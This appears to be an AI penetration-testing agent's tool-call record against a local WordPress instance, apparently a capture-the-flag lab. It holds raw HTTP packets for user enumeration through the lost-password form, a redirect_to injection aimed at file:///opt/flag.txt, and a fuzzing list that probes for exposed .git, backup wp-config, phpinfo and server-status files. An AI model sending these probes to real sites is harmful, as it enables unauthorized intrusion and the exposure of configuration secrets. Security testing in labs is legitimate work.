# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"lostpassword-admin-enum","params":{"body":"user_login=admin\u0026redirect_to=\u0026wp-submit=Get%20New%20Password","content-type":"application/x-www-form-urlencoded","method":"POST","packet":"POST /wp-login.php?action=lostpassword HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nuser_login=admin\u0026redirect_to=\u0026wp-submit=Get+New+Password","redirect-times":0},"reason":"lostpassword 提交 admin 验证用户存在性与邮件配置（可能暴露错误差异）","tool_name":"do_http_request"},{"identifier":"lostpassword-unknown-user","params":{"body":"user_login=nonexistentuser123\u0026redirect_to=\u0026wp-submit=Get%20New%20Password","content-type":"application/x-www-form-urlencoded","method":"POST","packet":"POST /wp-login.php?action=lostpassword HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nuser_login=nonexistentuser123\u0026redirect_to=\u0026wp-submit=Get+New+Password","redirect-times":0},"reason":"未知用户对照，找用户枚举差异","tool_name":"do_http_request"},{"identifier":"login-redirect-inject","params":{"max-body-size":3000,"packet":"GET /wp-login.php?redirect_to=file:///opt/flag.txt\u0026action=login HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0\r\n\r\n","redirect-times":0},"reason":"redirect_to 参数注入探测","tool_name":"do_http_request"},{"identifier":"phpinfo-probe","params":{"fuzztag":true,"max-requests":12,"packet":"GET {{list::row(/phpinfo.php|/info.php|/test.php|/wp-admin/phpinfo.php|/server-status|/server-info|/.git/HEAD|/wp-config.php~|/.htaccess|/.well-known/|/composer.json|/package.json)}} HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0\r\n\r\n","redirect-times":0},"reason":"phpinfo/server-status/git 泄露面探测","tool_name":"do_http_request"}],"identifier":"login_bypass_and_leaks"}
```

